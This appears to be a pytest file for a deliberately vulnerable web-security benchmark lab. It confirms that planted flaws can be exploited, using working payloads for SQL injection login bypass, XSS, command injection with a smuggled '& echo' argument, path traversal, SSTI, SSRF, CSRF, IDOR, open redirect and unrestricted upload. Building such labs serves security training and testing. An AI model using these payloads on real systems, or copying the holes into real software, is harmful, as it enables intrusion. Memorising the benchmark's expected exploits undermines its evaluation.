import json
from io import BytesIO
from pathlib import Path

from lab.websecbench.app import UPLOAD_DIR, app
from lab.websecbench.internal_app import start_internal_server

ROOT = Path(__file__).resolve().parents[1]


def client():
    app.config.update(TESTING=True)
    return app.test_client()


def test_health():
    r = client().get("/health")
    assert r.status_code == 200
    assert r.get_json()["status"] == "ok"


def test_sqli_login_bypass():
    r = client().post("/login", data={"username": "' OR '1'='1' -- ", "password": "wrong"})
    assert r.status_code == 200
    assert r.get_json()["ok"] is True


def test_sqli_admin_takeover_and_admin_flag():
    c = client()
    r = c.post("/login", data={"username": "' OR username = 'admin' -- ", "password": "x"})
    assert r.status_code == 200
    data = r.get_json()
    assert data["ok"] is True
    assert data["user"]["role"] == "admin"
    page = c.get("/admin")
    assert page.status_code == 200
    assert "WSB{admin-panel}" in page.get_data(as_text=True)


def test_admin_requires_admin_session():
    r = client().get("/admin")
    assert r.status_code == 403


def test_reflected_xss():
    payload = "<script>alert(1)</script>"
    r = client().get("/search", query_string={"q": payload})
    assert payload in r.get_data(as_text=True)


def test_stored_xss_roundtrip():
    c = client()
    payload = "<img src=x onerror=alert(1)>"
    c.post("/guestbook", data={"message": payload})
    assert payload in c.get("/guestbook").get_data(as_text=True)


def test_idor():
    r = client().get("/api/users/2")
    assert r.status_code == 200
    assert r.get_json()["username"] == "bob"


def test_command_injection():
    r = client().get("/ping", query_string={"host": "127.0.0.1 & echo WSB_CMD"})
    assert "WSB_CMD" in r.get_json()["stdout"]


def test_path_traversal():
    r = client().get("/files", query_string={"name": "../secret.txt"})
    assert "WSB{path-traversal-secret}" in r.get_data(as_text=True)


def test_ssti():
    r = client().get("/greet", query_string={"name": "{{7*7}}"})
    body = r.get_data(as_text=True)
    assert "49" in body
    # The verifier requires the evaluated result to replace the raw expression.
    assert "{{7*7}}" not in body


def test_ui_pages_render_templates():
    c = client()
    assert "Classic Interactive Pages" in c.get("/").get_data(as_text=True)
    assert "Sign in to NovaPortal" in c.get("/login").get_data(as_text=True)
    portal = c.get("/portal").get_data(as_text=True)
    assert "/static/portal.js" in portal
    assert "/static/portal-ui.js" in portal
    assert "/api/v2/reports/audit" in portal


def test_open_redirect():
    r = client().get("/redirect", query_string={"next": "https://example.com/"})
    assert r.status_code == 302
    assert r.headers["Location"] == "https://example.com/"


def test_unrestricted_upload():
    c = client()
    r = c.post(
        "/upload",
        data={"file": (BytesIO(b"print('hi')"), "probe.py")},
        content_type="multipart/form-data",
    )
    assert r.status_code == 200
    try:
        served = c.get(r.get_json()["url"])
        assert served.data == b"print('hi')"
        served.close()
    finally:
        (UPLOAD_DIR / "probe.py").unlink(missing_ok=True)


def test_csrf_email_change():
    r = client().post("/account/email", data={"user_id": "2", "email": "attacker@lab.local"})
    assert r.status_code == 200
    assert r.get_json()["email"] == "attacker@lab.local"
    state = client().get("/api/account/2")
    assert state.status_code == 200
    assert state.get_json()["email"] == "attacker@lab.local"


def test_ssrf_reaches_internal_only_service():
    srv = start_internal_server(port=0)
    try:
        url = f"http://127.0.0.1:{srv.server_port}/secret"
        r = client().get("/fetch", query_string={"url": url})
        assert r.status_code == 200
        assert "WSB{internal-ssrf-secret}" in r.get_data(as_text=True)
    finally:
        srv.shutdown()
        srv.server_close()


def test_ground_truth_has_12_classes():
    gt = json.loads((ROOT / "lab/ground-truth/ground-truth.json").read_text(encoding="utf-8"))
    vulns = gt["vulnerabilities"]
    assert len(vulns) == 12
    assert len({v["category"] for v in vulns}) == 12


def test_ground_truth_has_exploit_specs_for_all_classes():
    gt = json.loads((ROOT / "lab/ground-truth/ground-truth.json").read_text(encoding="utf-8"))
    for vuln in gt["vulnerabilities"]:
        exploit = vuln["exploit"]
        assert exploit["goal"]
        assert exploit["impact"]
        assert exploit["proof_type"]
        assert exploit["expected_proof"]
        assert exploit["severity"] in {"low", "medium", "high", "critical"}
